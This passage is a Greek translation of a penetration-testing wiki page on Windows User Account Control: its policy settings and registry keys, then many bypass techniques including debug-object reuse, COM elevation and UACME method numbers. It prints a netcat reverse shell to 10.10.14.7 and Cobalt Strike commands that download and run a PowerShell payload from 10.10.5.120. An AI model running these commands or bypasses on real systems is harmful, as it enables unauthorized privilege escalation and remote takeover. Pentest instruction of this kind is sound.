# <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Έλεγχος λογαριασμού χρήστη

{{#include ../../banners/hacktricks-training.md}}

## UAC

Ο [Έλεγχος λογαριασμού χρήστη (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) είναι μια δυνατότητα που ενεργοποιεί μια **προτροπή συγκατάθεσης για ενέργειες με αυξημένα δικαιώματα**. Οι εφαρμογές έχουν διαφορετικά επίπεδα `integrity`, και ένα πρόγραμμα με **υψηλό επίπεδο** μπορεί να εκτελέσει εργασίες που **ενδέχεται να θέσουν σε κίνδυνο το σύστημα**. Όταν είναι ενεργοποιημένο το UAC, οι εφαρμογές και οι εργασίες **εκτελούνται πάντα στο πλαίσιο ασφαλείας ενός λογαριασμού χωρίς δικαιώματα διαχειριστή** , εκτός εάν ένας διαχειριστής εξουσιοδοτήσει ρητά τις εφαρμογές/εργασίες να έχουν πρόσβαση στο σύστημα σε επίπεδο διαχειριστή. Πρόκειται για μια λειτουργία ευκολίας που προστατεύει τους διαχειριστές από ακούσιες αλλαγές, αλλά δεν θεωρείται όριο ασφαλείας.<sup>[[2]](#references)</sup>

Για περισσότερες πληροφορίες σχετικά με τα επίπεδα ακεραιότητας:


{{#ref}}
../windows-local-privilege-escalation/integrity-levels.md
{{#endref}}

Όταν εφαρμόζεται το UAC, ένας χρήστης-διαχειριστής λαμβάνει 2 διακριτικά: ένα διακριτικό τυπικού χρήστη, για την εκτέλεση συνήθων ενεργειών με μεσαίο επίπεδο ακεραιότητας, και ένα με τα δικαιώματα διαχειριστή.

Αυτή η [σελίδα](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) αναλύει λεπτομερώς τον τρόπο λειτουργίας του UAC και περιλαμβάνει τη διαδικασία σύνδεσης, την εμπειρία χρήστη, και την αρχιτεκτονική του UAC.<sup>[[2]](#references)</sup> Οι διαχειριστές μπορούν να χρησιμοποιούν πολιτικές ασφαλείας για να διαμορφώσουν τον τρόπο λειτουργίας του UAC ανάλογα με τις ανάγκες του οργανισμού τους σε τοπικό επίπεδο (χρησιμοποιώντας το secpol.msc), ή να τις διαμορφώσουν και να τις διανείμουν μέσω αντικειμένων πολιτικής ομάδας (GPO) σε περιβάλλον τομέα Active Directory. Οι διάφορες ρυθμίσεις αναλύονται λεπτομερώς [εδώ](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings). Υπάρχουν 10 ρυθμίσεις πολιτικής ομάδας που μπορούν να οριστούν για το UAC. Ο παρακάτω πίνακας παρέχει πρόσθετες λεπτομέρειες:

| Ρύθμιση πολιτικής ομάδας                                                                                                                                                                                                                                                                                                                                                           | Κλειδί μητρώου                | Προεπιλεγμένη ρύθμιση                                              |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------- | ------------------------------------------------------------ |
| [Έλεγχος λογαριασμού χρήστη: Λειτουργία έγκρισης διαχειριστή για τον ενσωματωμένο λογαριασμό διαχειριστή](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-admin-approval-mode-for-the-built-in-administrator-account)                                                                                                           | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\FilterAdministratorToken`   | `0` (Απενεργοποιημένο)                                             |
| [Έλεγχος λογαριασμού χρήστη: Συμπεριφορά της προτροπής ανύψωσης δικαιωμάτων για διαχειριστές στη λειτουργία έγκρισης διαχειριστή](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-administrators-in-admin-approval-mode)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` | `5` (Προτροπή για συγκατάθεση για αρχεία που δεν είναι δυαδικά αρχεία των Windows στην ασφαλή επιφάνεια εργασίας) |
| [Έλεγχος λογαριασμού χρήστη: Συμπεριφορά της προτροπής ανύψωσης δικαιωμάτων για τυπικούς χρήστες](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-standard-users)                                                                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorUser`  | `1` (Προτροπή για διαπιστευτήρια στην ασφαλή επιφάνεια εργασίας)         |
| [Έλεγχος λογαριασμού χρήστη: Εντοπισμός εγκαταστάσεων εφαρμογών και προτροπή για ανύψωση δικαιωμάτων](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-detect-application-installations-and-prompt-for-elevation)                                                                                                 | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableInstallerDetection`   | `1` (Ενεργοποιημένη· απενεργοποιημένη από προεπιλογή στην έκδοση Enterprise)           |
| [Έλεγχος λογαριασμού χρήστη: Να γίνεται ανύψωση δικαιωμάτων μόνο για εκτελέσιμα αρχεία που είναι υπογεγραμμένα και επικυρωμένα](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-executables-that-are-signed-and-validated)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ValidateAdminCodeSignatures` | `0` (Απενεργοποιημένο)                                             |
| [Έλεγχος λογαριασμού χρήστη: Να γίνεται ανύψωση δικαιωμάτων μόνο για εφαρμογές UIAccess που είναι εγκατεστημένες σε ασφαλείς θέσεις](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-uiaccess-applications-that-are-installed-in-secure-locations)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableSecureUIAPaths`       | `1` (Ενεργοποιημένο)                                              |
| [Έλεγχος λογαριασμού χρήστη: Εκτέλεση όλων των διαχειριστών σε λειτουργία έγκρισης διαχειριστή](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-run-all-administrators-in-admin-approval-mode)                                                                                                                            | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA`                  | `1` (Ενεργοποιημένο)                                              |
| [Έλεγχος λογαριασμού χρήστη: Να επιτρέπεται στις εφαρμογές UIAccess να ζητούν ανύψωση δικαιωμάτων χωρίς τη χρήση της ασφαλούς επιφάνειας εργασίας](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-allow-uiaccess-applications-to-prompt-for-elevation-without-using-the-secure-desktop)                                   | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableUIADesktopToggle`     | `0` (Απενεργοποιημένο)                                             |
| [Έλεγχος λογαριασμού χρήστη: Μετάβαση στην ασφαλή επιφάνεια εργασίας κατά την αίτηση ανύψωσης δικαιωμάτων](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-switch-to-the-secure-desktop-when-prompting-for-elevation)                                                                               | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\PromptOnSecureDesktop`      | `1` (Ενεργοποιημένο)                                              |
| [Έλεγχος λογαριασμού χρήστη: Εικονικοποίηση αποτυχιών εγγραφής αρχείων και μητρώου σε θέσεις ανά χρήστη](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-virtualize-file-and-registry-write-failures-to-per-user-locations)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableVirtualization`       | `1` (Ενεργοποιημένο)                                              |

### <span class="translation-source-anchor" id="policies-for-installing-software-on-windows"></span>Πολιτικές για την εγκατάσταση λογισμικού στα Windows

Οι **τοπικές πολιτικές ασφαλείας** ("secpol.msc" στα περισσότερα συστήματα) είναι ρυθμισμένες από προεπιλογή ώστε να **αποτρέπουν τους χρήστες χωρίς δικαιώματα διαχειριστή από την εγκατάσταση λογισμικού**. Αυτό σημαίνει ότι, ακόμη κι αν ένας χρήστης χωρίς δικαιώματα διαχειριστή μπορεί να κατεβάσει το πρόγραμμα εγκατάστασης του λογισμικού σας, δεν θα μπορεί να το εκτελέσει χωρίς λογαριασμό διαχειριστή.

### <span class="translation-source-anchor" id="registry-keys-to-force-uac-to-ask-for-elevation"></span>Κλειδιά μητρώου για υποχρεωτική αίτηση ανύψωσης δικαιωμάτων από τον UAC

Ως τυπικός χρήστης χωρίς δικαιώματα διαχειριστή, μπορείτε να διασφαλίσετε ότι ο «τυπικός» λογαριασμός **θα κληθεί από τον UAC να εισαγάγει διαπιστευτήρια** όταν επιχειρεί να εκτελέσει ορισμένες ενέργειες. Για αυτήν την ενέργεια απαιτείται τροποποίηση ορισμένων **κλειδιών μητρώου**, για την οποία χρειάζεστε δικαιώματα διαχειριστή, εκτός εάν υπάρχει **παράκαμψη του UAC** ή ο εισβολέας είναι ήδη συνδεδεμένος ως διαχειριστής.

Ακόμη κι αν ο χρήστης ανήκει στην ομάδα **Administrators** , αυτές οι αλλαγές αναγκάζουν τον χρήστη να **εισαγάγει ξανά τα διαπιστευτήρια του λογαριασμού του** για να εκτελέσει ενέργειες διαχείρισης.

**Στην πράξη, αυτό είναι χρήσιμο μόνο εάν έχετε ήδη διακριτικό με αυξημένα δικαιώματα, δυνατότητα παράκαμψης του UAC ή εσφαλμένη ρύθμιση που σας επιτρέπει να αλλάξετε αυτά τα κλειδιά· διαφορετικά, η ίδια η εγγραφή στο μητρώο αποκλείεται.**

Τα κλειδιά και οι καταχωρίσεις μητρώου που πρέπει να αλλάξετε είναι τα εξής (με τις προεπιλεγμένες τιμές τους σε παρένθεση):

- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`:
  - `ConsentPromptBehaviorUser` = 1 (3)
  - `ConsentPromptBehaviorAdmin` = 1 (5)
  - `PromptOnSecureDesktop` = 1 (1)

Αυτό μπορεί επίσης να γίνει χειροκίνητα μέσω του εργαλείου «Τοπική πολιτική ασφαλείας». Μετά την αλλαγή, για τις διαχειριστικές λειτουργίες ζητείται από τον χρήστη να εισαγάγει ξανά τα διαπιστευτήριά του.

### <span class="translation-source-anchor" id="note"></span>Σημείωση

**Ο Έλεγχος λογαριασμού χρήστη δεν αποτελεί όριο ασφαλείας.** Επομένως, οι τυπικοί χρήστες δεν μπορούν να ξεφύγουν από τους λογαριασμούς τους και να αποκτήσουν δικαιώματα διαχειριστή χωρίς εκμετάλλευση τοπικής κλιμάκωσης προνομίων.

### <span class="translation-source-anchor" id="ask-for-full-computer-access-to-a-user"></span>Ζητήστε από έναν χρήστη «πλήρη πρόσβαση στον υπολογιστή»

```powershell
hostname | Set-Clipboard
Enable-PSRemoting -SkipNetworkProfileCheck -Force

cd C:\Users\hacedorderanas\Desktop
New-PSSession -Name "Case ID: 1527846" -ComputerName hostname
Enter-PSSession -ComputerName hostname
```

### <span class="translation-source-anchor" id="uac-privileges"></span>Προνόμια UAC

- Η Προστατευμένη λειτουργία του Internet Explorer χρησιμοποιεί ελέγχους ακεραιότητας για να εμποδίζει διεργασίες υψηλού επιπέδου ακεραιότητας (όπως τα προγράμματα περιήγησης στο Web) να έχουν πρόσβαση σε δεδομένα χαμηλού επιπέδου ακεραιότητας (όπως ο φάκελος προσωρινών αρχείων Internet). Αυτό επιτυγχάνεται εκτελώντας το πρόγραμμα περιήγησης με διακριτικό χαμηλού επιπέδου ακεραιότητας. Όταν το πρόγραμμα περιήγησης επιχειρεί να αποκτήσει πρόσβαση σε δεδομένα που είναι αποθηκευμένα στη ζώνη χαμηλού επιπέδου ακεραιότητας, το λειτουργικό σύστημα ελέγχει το επίπεδο ακεραιότητας της διεργασίας και επιτρέπει ανάλογα την πρόσβαση. Αυτή η δυνατότητα συμβάλλει στην αποτροπή επιθέσεων απομακρυσμένης εκτέλεσης κώδικα από το να αποκτήσουν πρόσβαση σε ευαίσθητα δεδομένα του συστήματος.
- Όταν ένας χρήστης συνδέεται στα Windows, το σύστημα δημιουργεί ένα διακριτικό πρόσβασης που περιέχει μια λίστα με τα δικαιώματα του χρήστη. Τα δικαιώματα ορίζονται ως ο συνδυασμός των δικαιωμάτων και των δυνατοτήτων ενός χρήστη. Το διακριτικό περιέχει επίσης μια λίστα με τα διαπιστευτήρια του χρήστη, τα οποία χρησιμοποιούνται για την πιστοποίηση του χρήστη στον υπολογιστή και σε πόρους του δικτύου.

### <span class="translation-source-anchor" id="autoadminlogon"></span>Αυτόματη σύνδεση διαχειριστή

Για να ρυθμίσετε τα Windows ώστε να συνδέουν αυτόματα έναν συγκεκριμένο χρήστη κατά την εκκίνηση, ορίστε το **κλειδί μητρώου `AutoAdminLogon`**. Αυτό είναι χρήσιμο σε περιβάλλοντα περιπτέρων ή για σκοπούς δοκιμών. Χρησιμοποιήστε το μόνο σε ασφαλή συστήματα, καθώς εκθέτει τον κωδικό πρόσβασης στο μητρώο.

Ορίστε τα ακόλουθα κλειδιά χρησιμοποιώντας τον Επεξεργαστή Μητρώου ή την εντολή `reg add`:

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`:
  - `AutoAdminLogon` = 1
  - `DefaultUsername` = όνομα χρήστη
  - `DefaultPassword` = κωδικός πρόσβασης

Για να επαναφέρετε την κανονική συμπεριφορά σύνδεσης, ορίστε το `AutoAdminLogon` σε 0.

## <span class="translation-source-anchor" id="uac-bypass"></span>Παράκαμψη UAC

> [!TIP]
> Σημειώστε ότι, αν έχετε γραφική πρόσβαση στον υπολογιστή-στόχο, η παράκαμψη UAC είναι απλή, καθώς μπορείτε απλώς να κάνετε κλικ στο «Ναι» όταν εμφανιστεί το μήνυμα UAC

Η παράκαμψη UAC είναι απαραίτητη στην εξής περίπτωση: **το UAC είναι ενεργοποιημένο, η διεργασία σας εκτελείται σε περιβάλλον μεσαίου επιπέδου ακεραιότητας και ο χρήστης σας ανήκει στην ομάδα διαχειριστών**.

Είναι σημαντικό να αναφέρουμε ότι είναι **πολύ δυσκολότερη η παράκαμψη του UAC όταν βρίσκεται στο υψηλότερο επίπεδο ασφαλείας (Always) απ’ ό,τι σε οποιοδήποτε από τα άλλα επίπεδα (Default).**

### <span class="translation-source-anchor" id="fast-triage-from-a-medium-integrity-shell"></span>Γρήγορη διαλογή από κέλυφος μεσαίου επιπέδου ακεραιότητας

Πριν επιχειρήσετε παράκαμψη, επιβεβαιώστε ότι βρίσκεστε στο σωστό σενάριο και αντιστοιχίστε την έκδοση του συστήματος του κεντρικού υπολογιστή με γνωστές μεθόδους που λειτουργούν:

```powershell
whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop
powershell -c "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR"
schtasks /Query /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

Πρακτικές σημειώσεις:
- Αν το `EnableLUA=0`, δεν χρειάζεστε παράκαμψη: οποιοδήποτε διακριτικό διαχειριστή μπορεί να ζητήσει απευθείας υψηλό επίπεδο ακεραιότητας.
- Το `ConsentPromptBehaviorAdmin=2` ή `5` είναι το συνηθισμένο σενάριο για παρακάμψεις αυτόματης ανύψωσης ή βασισμένες σε COM.
- Η επιλογή `Always Notify` ανεβάζει τον πήχη, αλλά θα πρέπει και πάλι να δοκιμάσετε την ακριβή έκδοση αντί να θεωρήσετε ότι θα αποτύχει: το UACME εξακολουθεί να παρακολουθεί ορισμένες μεθόδους `AlwaysNotify compatible` σε σύγχρονες εκδόσεις των Windows.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="uac-disabled"></span>Το UAC είναι απενεργοποιημένο

Αν το UAC είναι ήδη απενεργοποιημένο (`ConsentPromptBehaviorAdmin` είναι **`0`**), μπορείτε να **εκτελέσετε ένα αντίστροφο κέλυφος με δικαιώματα διαχειριστή** (υψηλό επίπεδο ακεραιότητας) χρησιμοποιώντας κάτι σαν:

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell 10.10.14.7 4444"
```

#### <span class="translation-source-anchor" id="uac-bypass-with-token-duplication"></span>Παράκαμψη UAC με αντιγραφή διακριτικού πρόσβασης

- [https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/](https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/)
- [https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html](https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html)

### <span class="translation-source-anchor" id="local-rpc--reusable-debug-object"></span>Τοπικό RPC + επαναχρησιμοποιήσιμο αντικείμενο εντοπισμού σφαλμάτων

Η τοπική διεπαφή RPC του AppInfo `201ef99a-7fa0-444c-9399-19ba84f12a1a` μπορεί να δημιουργήσει μια διεργασία με ενεργοποιημένο τον εντοπισμό σφαλμάτων. Οι διεργασίες που δημιουργούνται με εντοπισμό σφαλμάτων στο ίδιο νήμα μοιράζονται το αντικείμενο εντοπισμού σφαλμάτων του νήματος· ένα συμβάν εντοπισμού σφαλμάτων δημιουργίας παρέχει λαβή διεργασίας με πλήρη πρόσβαση, ακόμη κι όταν το ίδιο το αποτέλεσμα RPC παρέχει μόνο περιορισμένη πρόσβαση. Έτσι, η επαναχρησιμοποίηση αντικειμένου εντοπισμού σφαλμάτων γίνεται ένα μέσο UAC για ένα μέλος της ομάδας Administrators με μεσαίο επίπεδο ακεραιότητας.<sup>[[11]](#references)[[12]](#references)</sup>

Μια πρακτική ακολουθία ενεργειών είναι:<sup>[[11]](#references)[[12]](#references)</sup>

1. Καλέστε τη μέθοδο τοπικού RPC (απευθείας ή μέσω του `NdrAsyncClientCall`) για να δημιουργήσετε μια αναλώσιμη μη ανυψωμένη διεργασία με ενεργοποιημένο τον εντοπισμό σφαλμάτων.
2. Υποβάλετε ερώτημα για το `ProcessDebugObjectHandle` με το `NtQueryInformationProcess`, αποσυνδέστε το με το `NtRemoveProcessDebug`, διατηρήστε το αντικείμενο και τερματίστε την αναλώσιμη διεργασία.
3. Χρησιμοποιήστε την ίδια διεπαφή RPC για να δημιουργήσετε μια έμπιστη διεργασία που ανυψώνεται αυτόματα και, στη συνέχεια, συσχετίστε το αποθηκευμένο αντικείμενο με το νήμα που καλεί μέσω του `DbgUiSetThreadDebugObject`.
4. Καλέστε το `WaitForDebugEvent` και λάβετε τη λαβή διεργασίας του `CREATE_PROCESS_DEBUG_EVENT`· αντιγράψτε τη με το `NtDuplicateObject` πριν συνεχίσετε.
5. Παρέχετε την αντιγραμμένη λαβή στο `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...)` και εκκινήστε το ωφέλιμο φορτίο με μια εκτεταμένη δομή πληροφοριών εκκίνησης. Έτσι, επαναχρησιμοποιείται το πλαίσιο της ανυψωμένης διεργασίας και η θυγατρική διεργασία αποκτά σχέση γονέα που φαίνεται έμπιστη.

Αναζητήστε τη σύντομη ακολουθία και όχι μόνο το δυαδικό αρχείο που ανυψώνεται αυτόματα: δημιουργία διεργασίας μέσω τοπικού RPC του AppInfo, ερωτήματα για το `ProcessDebugObjectHandle`, αποσύνδεση/επανασύνδεση του προγράμματος εντοπισμού σφαλμάτων, άμεσο συμβάν εντοπισμού σφαλμάτων δημιουργίας, αντιγραφή λαβής, και μια θυγατρική διεργασία της οποίας ο καταγεγραμμένος γονέας δεν αντιστοιχεί στη διεργασία που εκτέλεσε τα API δημιουργίας.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="very-basic-uac-bypass-full-file-system-access"></span>**Πολύ** βασική «παράκαμψη» UAC (πλήρης πρόσβαση στο σύστημα αρχείων)

Αν έχετε κέλυφος με χρήστη που ανήκει στην ομάδα Administrators, μπορείτε να **προσαρτήσετε τον κοινόχρηστο πόρο C$** μέσω SMB (σύστημα αρχείων) τοπικά ως νέο δίσκο και θα έχετε **πρόσβαση σε όλα τα στοιχεία του συστήματος αρχείων** (ακόμη και στον προσωπικό φάκελο του Administrator).

> [!WARNING]
> **Φαίνεται ότι αυτό το τέχνασμα δεν λειτουργεί πλέον**

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### <span class="translation-source-anchor" id="uac-bypass-with-cobalt-strike"></span>Παράκαμψη UAC με το Cobalt Strike

Οι τεχνικές του Cobalt Strike λειτουργούν μόνο αν το UAC δεν έχει ρυθμιστεί στο μέγιστο επίπεδο ασφάλειας

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
```

Τα **Empire** και **Metasploit** διαθέτουν επίσης διάφορες λειτουργικές μονάδες για να **παρακάμπτουν** το **UAC**.

### <span class="translation-source-anchor" id="elevated-com-interfaces-icmluautil--cmstplua"></span>Ανυψωμένες διεπαφές COM (`ICMLuaUtil` / `CMSTPLUA`)

Τα αντικείμενα COM που ανυψώνονται αυτόματα εξακολουθούν να αποτελούν πρακτική επιφάνεια επίθεσης UAC σε σύγχρονες εκδόσεις. Το `ICMLuaUtil` εξακολουθεί να καταγράφεται από το UACME ως λειτουργικό στις τρέχουσες εκδόσεις των Windows, ενώ τα εργαλεία επιθετικής ασφάλειας συνεχίζουν να προσαρμόζουν το `CMSTPLUA`, συνδυάζοντας μια διεργασία διαδραστικής επιφάνειας εργασίας, εκτέλεση 64 bit και, ορισμένες φορές, πλαστοπροσωπία PEB/διεργασίας πριν από την κλήση του COM Elevation Moniker.<sup>[[3]](#references)</sup>

Πρακτικές συμβουλές:
- Προτιμήστε μια διεργασία **64-bit** στην **διαδραστική συνεδρία** του χρήστη (συνήθως το `explorer.exe` ή μια θυγατρική του).
- Αν αποτύχει ένα ακατέργαστο κέλυφος, δοκιμάστε ξανά μέσω μιας υλοποίησης BOF / UACME αντί για έναν απλοϊκό περιβλητή `CreateProcess`.
- Αναμένεται η εκτέλεση της θυγατρικής διεργασίας να γίνει σε **ξεχωριστή διεργασία με αυξημένα δικαιώματα**· πολλά BOF δεν αυξάνουν επιτόπου τα δικαιώματα του τρέχοντος beacon.

### <span class="translation-source-anchor" id="krbuacbypass"></span>Παράκαμψη KRBUAC

Τεκμηρίωση και εργαλείο στο [https://github.com/wh0amitz/KRBUACBypass](https://github.com/wh0amitz/KRBUACBypass)

### <span class="translation-source-anchor" id="uac-bypass-exploits"></span>Εκμεταλλεύσεις παράκαμψης UAC

Το [**UACME**](https://github.com/hfiref0x/UACME) είναι μια συλλογή τεχνικών παράκαμψης του UAC. Μεταγλωττίστε το με Visual Studio ή MSBuild· η διαδικασία δημιουργεί αρκετά εκτελέσιμα αρχεία (για παράδειγμα, `Source\Akagi\output\x64\Debug\Akagi.exe`), επομένως επιλέξτε τη μέθοδο που ταιριάζει στην έκδοση του συστήματος-στόχου.<sup>[[3]](#references)</sup>\
Προσοχή: ορισμένες παρακάμψεις εκκινούν ορατά προγράμματα ή εμφανίζουν προτροπές που μπορεί να ειδοποιήσουν τον χρήστη.<sup>[[3]](#references)</sup>

Το UACME αναφέρει την **έκδοση build από την οποία άρχισε να λειτουργεί κάθε τεχνική**.<sup>[[3]](#references)</sup> Μπορείτε να αναζητήσετε μια τεχνική που επηρεάζει τις εκδόσεις σας:

```powershell
PS C:\> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0
```

Επίσης, χρησιμοποιώντας [αυτήν](https://en.wikipedia.org/wiki/Windows_10_version_history) τη σελίδα, μπορείτε να βρείτε την έκδοση Windows `1607` από τους αριθμούς build.

Μια πρακτική ροή εργασίας είναι να **προσδιορίσετε πρώτα το build του συστήματος** και έπειτα να ενεργοποιήσετε τη μέθοδο που αντιστοιχεί:

```cmd
python main.py --scan uac
Akagi64.exe 33 C:\Windows\System32\cmd.exe
```

- Το `WinPwnage` συγκρίνει γρήγορα το τοπικό build με τις γνωστές μεθόδους UAC, κάτι που είναι χρήσιμο για να απορρίπτετε γρήγορα PoC που δεν λειτουργούν.<sup>[[4]](#references)</sup>
- Το `UACME` παραμένει ο καλύτερος δημόσια διαθέσιμος κατάλογος για την αντιστοίχιση μιας παράκαμψης με ένα συγκεκριμένο build. Η έκδοση 3.7.1 πρόσθεσε τις μεθόδους 83–85, ενώ η προηγούμενη έκδοση επανέλεγξε τις υπάρχουσες μεθόδους στα **Windows 11 25H2**· ελέγξτε ξανά τον πίνακα μεθόδων και τις σημειώσεις έκδοσης αντί να θεωρείτε ότι ένα παλιό PoC εξακολουθεί να εφαρμόζεται χωρίς αλλαγές.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="always-notify-capable-wnfuiaccess-chains-uacme-371"></span>Αλυσίδες WNF/UIAccess συμβατές με Always Notify (UACME 3.7.1)

Η επιλογή `Always Notify` δεν εξαλείφει κάθε παράκαμψη UAC. Το UACME 3.7.1 υλοποιεί τρεις νέες μεθόδους x64 που συνδυάζουν κατάσταση περιβάλλοντος/πρωτοκόλλου ελεγχόμενη από τον χρήστη με συμπεριφορά προγραμματισμένων εργασιών ή UIAccess με αυξημένα δικαιώματα, και τις χαρακτηρίζει όλες συμβατές με `AlwaysNotify compatible`:<sup>[[3]](#references)[[9]](#references)</sup>

- **83 — UnifiedConsent:** ανακατευθύνετε το `SystemRoot`, ώστε το WNF που ενεργοποιείται από το `\Microsoft\Windows\ConsentUX\UnifiedConsent\UnifiedConsentSyncTask` να κάνει το `taskhostw.exe` με αυξημένα δικαιώματα να φορτώσει πλευρικά το `unifiedconsent.dll`. Το UACME την καταγράφει από το Windows 10 build 19041.
- **84 — TabTip:** χρησιμοποιήστε τον ίδιο μηχανισμό μεταβλητής περιβάλλοντος εναντίον του UIAccess `TabTip.exe`, το οποίο φορτώνει τα `windows.storage.dll`, `ApplicationTargetedFeatureDatabase.dll` ή `rsaenh.dll`, ανάλογα με το build, και κατόπιν μεταβείτε από το περιβάλλον UIAccess υψηλής ακεραιότητας που προκύπτει. Το UACME την καταγράφει από τα Windows 8.1 / Server 2016.
- **85 — Narrator:** υποκλέψτε το πρωτόκολλο `feedback-hub` ανά χρήστη, χειριστείτε το Narrator με `Alt+CapsLock+F` και, στη συνέχεια, εκκινήστε ένα εγγράψιμο αντίγραφο του `osk.exe` που φορτώνει πλευρικά το `OskSupport.dll`. Απαιτείται διαδραστική επιφάνεια εργασίας· η μέθοδος καταγράφεται από τα Windows 10 1809 / Server 2019.

Αφού δημιουργήσετε τις μονάδες payload και το Akagi, όπως περιγράφεται στην τεκμηρίωση του UACME, καλέστε τον αντίστοιχο αριθμό μεθόδου (η προαιρετική εντολή έχει ως προεπιλογή το `cmd.exe`):

```cmd
Akagi64.exe 83 C:\Windows\System32\cmd.exe
Akagi64.exe 84 C:\Windows\System32\cmd.exe
Akagi64.exe 85 C:\Windows\System32\cmd.exe
```

Οι μέθοδοι 84 και 85 εξαρτώνται από το UIAccess/την αλληλεπίδραση με την επιφάνεια εργασίας, επομένως μην περιμένετε να λειτουργήσουν χωρίς αλλαγές από την Session 0 ή από κέλυφος μη διαδραστικής υπηρεσίας. Και οι τρεις τροποποιούν την κατάσταση περιβάλλοντος/πρωτοκόλλου και τοποθετούν DLL· επιθεωρήστε την υλοποίηση και αφαιρέστε αυτά τα τεχνουργήματα μετά τη δοκιμή.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="quick-assist-webview2-loader-override-always-notify"></span>Παράκαμψη του WebView2 loader του Quick Assist (Να ειδοποιείται πάντα)

